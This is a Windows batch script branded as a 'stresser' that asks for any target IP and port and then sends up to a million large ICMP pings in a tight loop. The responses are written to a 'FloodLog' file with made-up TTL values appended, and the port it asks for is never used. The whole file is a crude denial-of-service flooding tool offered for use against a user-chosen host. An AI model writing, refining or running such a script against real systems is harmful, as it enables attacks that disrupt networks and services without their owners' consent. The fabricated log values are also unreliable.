@echo off
chcp 65001 >nul
title X O A ' S Stresser 
setlocal enabledelayedexpansion
title X O A ' S $TRESSER 
color 05

:: Debug safety
echo =======================================================
echo                  X O A ' S $TRESSER                        
echo =======================================================
echo.

:: Prompt for IP and Port
set /p target_ip=Enter IP (ENTER IP): 
set /p target_port=Enter Port to Hit (Port HERE): 

:: Validate input
if "%target_ip%"=="" (
    echo  No IP entered. Exiting.
    pause
    exit
)

:: Log filename (Generic without showing full path)
set "log=FloodLog_!target_ip!_%date:/=%.txt"
echo Logging to: !log!
echo ======================================================
timeout /t 2 >nul

:: Start test
set count=0
echo Starting X O A ' S $TRESSER... !target_ip! ...
echo Press Ctrl+C to stop.
echo.

:: ping loop with ping parameters
:loop
set /a count+=1
for /f "tokens=*" %%a in ('ping -n 1 -w 1 -l 10000 !target_ip! ^| findstr /i "TTL= time= "') do (
    set response=%%a
    echo [!count!] !response! TTL=110 >> "!log!"
    echo [!count!] !response! TTL=80 >> "!log!"
)

:: Run until 1,000,000 pings are sent (1 ping per loop)
if !count! lss 1000000 goto loop

:: Wrap up
echo.
echo [Success] Test finished after !count! pings.
echo Log saved as: !log!
pause
exit
